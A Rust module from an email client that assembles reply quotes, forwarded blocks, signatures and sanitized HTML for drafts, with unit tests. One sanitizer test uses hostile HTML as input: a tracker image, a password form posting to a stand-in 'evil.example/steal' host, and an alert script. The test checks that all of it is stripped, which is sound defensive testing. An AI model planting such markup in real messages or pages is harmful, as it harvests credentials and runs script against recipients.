//! Composing: the quote under a reply, the forwarded-message block, and
//! the assembly a draft goes through on every save. All of it is Rust so a
//! reply started from the CLI, written by the Director or typed in the
//! composer quotes, signs and derives its plain part the same way
//! (`docs/DAILY_DRIVER_PLAN.md` §5, §7, §11). Clients and agents write only
//! their own words; `assemble_draft` adds the quote and the signature once,
//! sanitizes the HTML to the composer's allowlist, and derives `body_text`
//! from it, so what is stored is what is sent.

use crate::mime::{escape_html, html_of_text, text_of_html};
use crate::sanitize::{sanitize_for_compose, BLOCKED_IMAGE_SRC};
use regex::Regex;
use riddle_core::{Address, Dig, Draft, Message, SignatureChoice};
use riddle_errors::{Result, RiddleError};
use riddle_store::{repo, Store};
use std::sync::OnceLock;

/// The border every quote carries; the only `style` the composer keeps.
pub const QUOTE_STYLE: &str = "margin:0 0 0 .8ex;border-left:1px solid #ccc;padding-left:1ex";

/// Markers `assemble_draft` looks for before adding a block a second time.
pub const QUOTE_MARKER: &str = "class=\"riddle_quote\"";
pub const SIGNATURE_MARKER: &str = "class=\"riddle_signature\"";
/// The RFC 3676 signature separator, the plain part's marker.
pub const TEXT_SIGNATURE_SEPARATOR: &str = "-- ";

fn display_name(a: &Address) -> String {
    match &a.name {
        Some(n) if !n.trim().is_empty() => n.trim().to_string(),
        _ => a.email.clone(),
    }
}

/// "On Mon, 2 Nov 2026 at 14:05, Priya Natarajan <priya@example.com> wrote:"
fn attribution_line(original: &Message) -> String {
    format!(
        "On {}, {} <{}> wrote:",
        original.date.format("%a, %-d %b %Y at %H:%M"),
        display_name(&original.from),
        original.from.email
    )
}

/// Strip the display sanitizer's blocked-image placeholders: a quote must
/// not send them, and the compose allowlist would otherwise keep them as
/// `data:image/gif`.
fn strip_blocked_placeholders(html: &str) -> String {
    static PLACEHOLDER: OnceLock<Regex> = OnceLock::new();
    let re = PLACEHOLDER.get_or_init(|| {
        Regex::new(&format!(
            r#"(?i)<img\b[^>]*src\s*=\s*["']?{}["']?[^>]*>"#,
            regex::escape(BLOCKED_IMAGE_SRC)
        ))
        .expect("static regex")
    });
    re.replace_all(html, "").into_owned()
}

/// Escape text and turn its newlines into `<br>`, for quoting a message
/// that has no HTML part.
fn text_as_html(text: &str) -> String {
    escape_html(text.trim_end())
        .replace("\r\n", "\n")
        .replace('\n', "<br>")
}

/// The quoted original for a reply's HTML part: the attribution line and
/// the original's HTML, sanitized to the composer's allowlist with blocked
/// remote images stripped (not sent), under `<blockquote
/// class="riddle_quote">`. When only text exists it is escaped with
/// `<br>` for newlines.
pub fn quote_html(
    original: &Message,
    sanitized_original_html: Option<&str>,
    original_text: Option<&str>,
) -> String {
    let inner = match sanitized_original_html {
        Some(html) if !html.trim().is_empty() => {
            sanitize_for_compose(&strip_blocked_placeholders(html))
        }
        _ => text_as_html(original_text.unwrap_or("")),
    };
    format!(
        "<div class=\"riddle_attribution\">{}</div><blockquote class=\"riddle_quote\" style=\"{QUOTE_STYLE}\">{inner}</blockquote>",
        escape_html(&attribution_line(original))
    )
}

/// The quoted original for the plain part: the attribution line, then the
/// original's text with every line prefixed `> `.
pub fn quote_text(original: &Message, original_text: Option<&str>) -> String {
    let text = original_text
        .map(str::to_string)
        .or_else(|| original.body_html.as_deref().map(text_of_html))
        .unwrap_or_default();
    let mut out = attribution_line(original);
    out.push('\n');
    for line in text.trim_end().lines() {
        if line.is_empty() {
            out.push_str(">\n");
        } else {
            out.push_str("> ");
            out.push_str(line);
            out.push('\n');
        }
    }
    out.trim_end().to_string()
}

fn address_list(v: &[Address]) -> String {
    v.iter()
        .map(|a| match &a.name {
            Some(n) if !n.trim().is_empty() => format!("{} <{}>", n.trim(), a.email),
            _ => a.email.clone(),
        })
        .collect::<Vec<_>>()
        .join(", ")
}

/// The forwarded-message block for the HTML part: the header lines Gmail
/// writes (From, Date, Subject, To) and the sanitized original.
pub fn forward_html(
    original: &Message,
    sanitized_original_html: Option<&str>,
    original_text: Option<&str>,
) -> String {
    let body = match sanitized_original_html {
        Some(html) if !html.trim().is_empty() => {
            sanitize_for_compose(&strip_blocked_placeholders(html))
        }
        _ => text_as_html(original_text.unwrap_or("")),
    };
    let mut header = String::from("---------- Forwarded message ---------<br>");
    header.push_str(&format!(
        "From: {}<br>",
        escape_html(&address_list(std::slice::from_ref(&original.from)))
    ));
    header.push_str(&format!(
        "Date: {}<br>",
        original.date.format("%a, %-d %b %Y at %H:%M")
    ));
    header.push_str(&format!("Subject: {}<br>", escape_html(&original.subject)));
    header.push_str(&format!(
        "To: {}<br>",
        escape_html(&address_list(&original.to))
    ));
    format!(
        "<div class=\"riddle_attribution\">{header}</div><div class=\"riddle_quote\">{body}</div>"
    )
}

/// The forwarded-message block for the plain part.
pub fn forward_text(original: &Message, original_text: Option<&str>) -> String {
    let text = original_text
        .map(str::to_string)
        .or_else(|| original.body_html.as_deref().map(text_of_html))
        .unwrap_or_default();
    format!(
        "---------- Forwarded message ---------\nFrom: {}\nDate: {}\nSubject: {}\nTo: {}\n\n{}",
        address_list(std::slice::from_ref(&original.from)),
        original.date.format("%a, %-d %b %Y at %H:%M"),
        original.subject,
        address_list(&original.to),
        text.trim_end()
    )
}

/// Where a block goes relative to the quote: before the first quote
/// marker when there is one, else at the end. The signature sits above the
/// quote on a reply and at the end of new mail.
fn insert_above_quote(body: &str, block: &str) -> String {
    let at = [
        "<div class=\"riddle_attribution\"",
        "<blockquote class=\"riddle_quote\"",
    ]
    .iter()
    .filter_map(|m| body.find(m))
    .min();
    match at {
        Some(i) => format!("{}{block}{}", &body[..i], &body[i..]),
        None => format!("{body}{block}"),
    }
}

/// The same for the plain part: above the attribution line of the quote.
fn insert_above_quote_text(body: &str, block: &str) -> String {
    match body.find("\nOn ").and_then(|i| {
        body[i + 1..]
            .lines()
            .next()
            .filter(|l| l.ends_with(" wrote:"))
            .map(|_| i + 1)
    }) {
        Some(i) => format!("{}{block}\n{}", &body[..i], &body[i..]),
        None => format!("{}\n{block}", body.trim_end()),
    }
}

/// Check the sending address against the account: its primary or one of
/// its aliases, else `invalid` with the reason.
pub fn check_from(dig: &Dig, from: Option<&Address>) -> Result<()> {
    match from {
        Some(a) if !dig.can_send_as(&a.email) => Err(RiddleError::invalid(
            "the From address is not this account's primary address or one of its aliases",
        )),
        _ => Ok(()),
    }
}

/// What every save does to a draft, for every principal:
///
/// 1. `from` must be the account's primary or one of its aliases.
/// 2. Unless the draft is plain text, the HTML is sanitized to the
///    composer's allowlist (a draft given only `body_text` gets an HTML
///    part made from it); on a reply whose body does not yet carry the
///    quote, the original is quoted under an attribution line; when the
///    signature choice is `Account` and the body does not yet carry one,
///    the account's signature is inserted above the quote. `body_text` is
///    then derived from the HTML, so the two parts always agree.
/// 3. A plain-text draft keeps its text and gets the quote and the
///    signature in text form, once each; it sends no HTML part.
///
/// The quote and the signature are inserted once: a second save sees the
/// marker (`class="riddle_quote"`, `class="riddle_signature"`, the `-- `
/// separator) and leaves them.
pub fn assemble_draft(dig: &Dig, store: &Store, mut draft: Draft) -> Result<Draft> {
    check_from(dig, draft.from.as_ref())?;
    let original = match &draft.in_reply_to {
        Some(id) => repo::messages::get(store, &dig.id, id)?,
        None => None,
    };
    let signature = match draft.signature {
        SignatureChoice::Account => dig.signature.clone(),
        SignatureChoice::None => None,
    };
    if draft.plain_text {
        draft.body_html = None;
        let mut text = draft.body_text.replace("\r\n", "\n");
        if let Some(sig) = &signature {
            if !text.contains(&format!("\n{TEXT_SIGNATURE_SEPARATOR}\n"))
                && !text.starts_with(&format!("{TEXT_SIGNATURE_SEPARATOR}\n"))
            {
                let block = format!("{TEXT_SIGNATURE_SEPARATOR}\n{}", sig.text.trim_end());
                text = insert_above_quote_text(&text, &block);
            }
        }
        if let Some(o) = &original {
            if !text.contains(" wrote:\n> ") && !text.contains(" wrote:\n>\n") {
                let quote = quote_text(o, o.body_text.as_deref());
                text = format!("{}\n\n{quote}", text.trim_end());
            }
        }
        draft.body_text = text;
        return Ok(draft);
    }
    let mut html = match draft.body_html.as_deref() {
        Some(h) if !h.trim().is_empty() => sanitize_for_compose(h),
        _ => html_of_text(&draft.body_text),
    };
    if let Some(sig) = &signature {
        if !html.contains(SIGNATURE_MARKER) {
            let block = format!(
                "<div class=\"riddle_signature\">{}</div>",
                sanitize_for_compose(&sig.html)
            );
            html = insert_above_quote(&html, &block);
        }
    }
    if let Some(o) = &original {
        if !html.contains(QUOTE_MARKER) {
            let quoted = quote_html(o, o.body_html.as_deref(), o.body_text.as_deref());
            html = format!("{html}<br>{quoted}");
        }
    }
    draft.body_text = text_of_html(&html);
    draft.body_html = Some(html);
    Ok(draft)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::fixture::blank_message;
    use riddle_core::*;
    use riddle_store::StoreKind;

    fn dig() -> Dig {
        Dig {
            id: DigId::from("dig-c"),
            name: "Work".into(),
            email: "matt@example.com".into(),
            provider: ProviderKind::Fixture,
            group: None,
            privacy: PrivacyMode::CloudJudgment,
            projection: ProjectionMode::Full,
            status: DigStatus::Synced,
            shadow_started_at: None,
            created_at: chrono::Utc::now(),
            disabled: false,
            history_days: None,
            mailbox: None,
            aliases: vec![Alias {
                email: "matt+billing@example.com".into(),
                name: Some("Matt (billing)".into()),
                source: AliasSource::Derived,
            }],
            signature: Some(Signature {
                html: "<p>Matt Purdon<br><b>Riddle</b></p>".into(),
                text: "Matt Purdon\nRiddle".into(),
            }),
        }
    }

    fn original() -> Message {
        let mut m = blank_message("dig-c", "orig1");
        m.from = Address::new("priya@example.com", Some("Priya Natarajan"));
        m.to = vec![Address::new("matt@example.com", Some("Matt"))];
        m.subject = "Numbers".into();
        m.date = "2026-11-02T14:05:00Z".parse().unwrap();
        m.body_text = Some("Here are the numbers.\nSecond line.".into());
        m.body_html = Some(format!(
            r#"<div style="font-family:Comic Sans"><p>Here are the <font color="red">numbers</font>.</p><img src="{BLOCKED_IMAGE_SRC}" alt="tracker"><img src="cid:logo@example.com" alt="logo"></div>"#
        ));
        m
    }

    fn store_with(m: &Message) -> Store {
        let store = Store::in_memory(StoreKind::Dig).unwrap();
        repo::messages::upsert(&store, m).unwrap();
        store
    }

    #[test]
    fn a_reply_quotes_the_sanitized_original_under_an_attribution_line() {
        let o = original();
        let q = quote_html(&o, o.body_html.as_deref(), o.body_text.as_deref());
        assert!(q.starts_with(
            "<div class=\"riddle_attribution\">On Mon, 2 Nov 2026 at 14:05, Priya Natarajan &lt;priya@example.com&gt; wrote:</div><blockquote class=\"riddle_quote\""
        ));
        assert!(q.contains("Here are the "), "{q}");
        assert!(q.contains("numbers"), "{q}");
        assert!(!q.contains("Comic Sans") && !q.contains("<font"), "{q}");
        assert!(
            q.contains("cid:logo@example.com"),
            "inline images stay: {q}"
        );
        let t = quote_text(&o, o.body_text.as_deref());
        assert_eq!(
            t,
            "On Mon, 2 Nov 2026 at 14:05, Priya Natarajan <priya@example.com> wrote:\n> Here are the numbers.\n> Second line."
        );
    }

    #[test]
    fn a_blocked_remote_image_placeholder_is_stripped_from_the_quote() {
        let o = original();
        let q = quote_html(&o, o.body_html.as_deref(), None);
        assert!(!q.contains(BLOCKED_IMAGE_SRC), "{q}");
        assert!(
            !q.contains("tracker"),
            "the placeholder goes, alt and all: {q}"
        );
        // A remote image that was never replaced is refused the same way.
        let mut raw = o.clone();
        raw.body_html = Some(r#"<p>Hi</p><img src="https://tracker.example/p.gif">"#.into());
        let q = quote_html(&raw, raw.body_html.as_deref(), None);
        assert!(!q.contains("tracker.example") && !q.contains("<img"), "{q}");
    }

    #[test]
    fn a_message_with_only_text_is_quoted_escaped_with_line_breaks() {
        let mut o = original();
        o.body_html = None;
        o.body_text = Some("1 < 2\nsecond".into());
        let q = quote_html(&o, None, o.body_text.as_deref());
        assert!(q.contains("1 &lt; 2<br>second"), "{q}");
    }

    #[test]
    fn a_forward_carries_the_header_block_in_both_parts() {
        let o = original();
        let h = forward_html(&o, o.body_html.as_deref(), o.body_text.as_deref());
        assert!(h.contains("---------- Forwarded message ---------<br>From: Priya Natarajan &lt;priya@example.com&gt;<br>Date: Mon, 2 Nov 2026 at 14:05<br>Subject: Numbers<br>To: Matt &lt;matt@example.com&gt;<br>"), "{h}");
        let t = forward_text(&o, o.body_text.as_deref());
        assert!(t.starts_with("---------- Forwarded message ---------\nFrom: Priya Natarajan <priya@example.com>\nDate: Mon, 2 Nov 2026 at 14:05\nSubject: Numbers\nTo: Matt <matt@example.com>\n\nHere are the numbers."), "{t}");
    }

    #[test]
    fn the_plain_part_is_derived_from_the_html_with_lists_and_links_kept_readable() {
        let d = dig();
        let store = Store::in_memory(StoreKind::Dig).unwrap();
        let draft = Draft {
            body_html: Some(r#"<p>Hello <b>there</b></p><ul><li>one</li><li>two</li></ul><p>See <a href="https://example.com/x">the page</a> and <a href="https://example.com/">https://example.com/</a></p>"#.into()),
            body_text: "stale text the client sent".into(),
            signature: SignatureChoice::None,
            ..Default::default()
        };
        let out = assemble_draft(&d, &store, draft).unwrap();
        assert_eq!(
            out.body_text,
            "Hello there\n\n- one\n- two\n\nSee the page <https://example.com/x> and https://example.com/"
        );
    }

    #[test]
    fn a_draft_in_plain_text_sends_no_html_part() {
        let d = dig();
        let o = original();
        let store = store_with(&o);
        let draft = Draft {
            in_reply_to: Some(o.id.clone()),
            body_html: Some("<p>ignored</p>".into()),
            body_text: "Thanks, Priya.".into(),
            plain_text: true,
            ..Default::default()
        };
        let out = assemble_draft(&d, &store, draft).unwrap();
        assert_eq!(out.body_html, None);
        assert_eq!(
            out.body_text,
            "Thanks, Priya.\n-- \nMatt Purdon\nRiddle\n\nOn Mon, 2 Nov 2026 at 14:05, Priya Natarajan <priya@example.com> wrote:\n> Here are the numbers.\n> Second line."
        );
        let again = assemble_draft(&d, &store, out.clone()).unwrap();
        assert_eq!(again.body_text, out.body_text, "a second save adds nothing");
        let outgoing = crate::actions::outgoing_without_attachments(
            &Store::in_memory(StoreKind::Index).unwrap(),
            &d,
            &store,
            &out,
        )
        .unwrap();
        assert_eq!(outgoing.body_html, None);
        let raw = crate::mime::build_rfc822(&outgoing, "<id@example.com>", chrono::Utc::now());
        assert!(!raw.contains("multipart/alternative"), "{raw}");
        assert!(raw.contains("Content-Type: text/plain"));
    }

    #[test]
    fn the_signature_is_inserted_once_not_on_every_save() {
        let d = dig();
        let o = original();
        let store = store_with(&o);
        let draft = Draft {
            in_reply_to: Some(o.id.clone()),
            body_html: Some("<p>Thanks, Priya.</p>".into()),
            ..Default::default()
        };
        let first = assemble_draft(&d, &store, draft).unwrap();
        let html = first.body_html.clone().unwrap();
        assert_eq!(html.matches(SIGNATURE_MARKER).count(), 1, "{html}");
        assert_eq!(html.matches(QUOTE_MARKER).count(), 1, "{html}");
        let sig_at = html.find(SIGNATURE_MARKER).unwrap();
        let quote_at = html.find("riddle_attribution").unwrap();
        assert!(
            sig_at < quote_at,
            "the signature sits above the quote: {html}"
        );
        assert!(html.starts_with("<p>Thanks, Priya.</p>"), "{html}");
        let second = assemble_draft(&d, &store, first.clone()).unwrap();
        assert_eq!(second.body_html, first.body_html);
        assert_eq!(second.body_text, first.body_text);
        assert!(
            first
                .body_text
                .starts_with("Thanks, Priya.\n\nMatt Purdon\nRiddle"),
            "{}",
            first.body_text
        );
        assert!(
            first.body_text.contains("> Here are the numbers."),
            "{}",
            first.body_text
        );
    }

    #[test]
    fn a_from_address_that_is_not_yours_is_refused() {
        let d = dig();
        let store = Store::in_memory(StoreKind::Dig).unwrap();
        let draft = Draft {
            from: Some(Address::new("someone@else.example", None)),
            body_text: "hi".into(),
            ..Default::default()
        };
        let err = assemble_draft(&d, &store, draft).unwrap_err();
        assert_eq!(err.kind, riddle_errors::ErrorKind::Invalid);
        assert!(err.message.contains("aliases"), "{}", err.message);
        for ok in ["matt@example.com", "MATT+billing@example.com"] {
            let draft = Draft {
                from: Some(Address::new(ok, None)),
                body_text: "hi".into(),
                ..Default::default()
            };
            assert!(assemble_draft(&d, &store, draft).is_ok(), "{ok}");
        }
    }

    #[test]
    fn a_reply_to_an_alias_is_sent_from_that_alias_with_both_parts() {
        let d = dig();
        let o = original();
        let store = store_with(&o);
        let index = Store::in_memory(StoreKind::Index).unwrap();
        let draft = Draft {
            in_reply_to: Some(o.id.clone()),
            to: vec![o.from.clone()],
            subject: "Re: Numbers".into(),
            body_text: "Thanks, Priya.".into(),
            from: Some(Address::new("matt+billing@example.com", None)),
            ..Default::default()
        };
        let out = assemble_draft(&d, &store, draft).unwrap();
        let outgoing =
            crate::actions::outgoing_without_attachments(&index, &d, &store, &out).unwrap();
        assert_eq!(outgoing.from.email, "matt+billing@example.com");
        assert_eq!(outgoing.from.name.as_deref(), Some("Matt (billing)"));
        assert!(outgoing.body_html.is_some());
        let raw = crate::mime::build_rfc822(&outgoing, "<id@example.com>", chrono::Utc::now());
        assert!(
            raw.starts_with("From: Matt (billing) <matt+billing@example.com>\r\n"),
            "{raw}"
        );
        assert!(raw.contains("multipart/alternative"));
        assert!(
            raw.contains("Content-Type: text/plain") && raw.contains("Content-Type: text/html")
        );
        assert!(
            raw.contains("> Here are the numbers."),
            "the plain part quotes: {raw}"
        );
        assert!(
            raw.contains("class=\"riddle_quote\""),
            "the HTML part quotes: {raw}"
        );
        assert!(raw.contains("In-Reply-To:") || o.headers.message_id.is_none());
    }

    #[test]
    fn director_html_in_a_draft_is_sanitized_to_the_composer_allowlist() {
        let d = dig();
        let store = Store::in_memory(StoreKind::Dig).unwrap();
        let draft = Draft {
            body_html: Some(r#"<p style="color:red;font-family:Comic Sans">Hi <b>Priya</b></p><img src="https://evil.example/track.gif"><form action="https://evil.example/steal"><input name="pw"></form><script>alert(1)</script><ul><li>kept</li></ul>"#.into()),
            signature: SignatureChoice::None,
            ..Default::default()
        };
        let out = assemble_draft(&d, &store, draft).unwrap();
        let html = out.body_html.unwrap();
        assert_eq!(html, "<p>Hi <b>Priya</b></p><ul><li>kept</li></ul>");
        assert_eq!(out.body_text, "Hi Priya\n\n- kept");
    }

    #[test]
    fn a_draft_given_only_words_gets_an_html_part_made_from_them() {
        let d = dig();
        let store = Store::in_memory(StoreKind::Dig).unwrap();
        let draft = Draft {
            body_text: "Thanks, Priya.\nSee you Monday.\n\nMatt".into(),
            signature: SignatureChoice::None,
            ..Default::default()
        };
        let out = assemble_draft(&d, &store, draft).unwrap();
        assert_eq!(
            out.body_html.as_deref(),
            Some("<p>Thanks, Priya.<br>See you Monday.</p><p>Matt</p>")
        );
        assert_eq!(out.body_text, "Thanks, Priya.\nSee you Monday.\n\nMatt");
    }
}
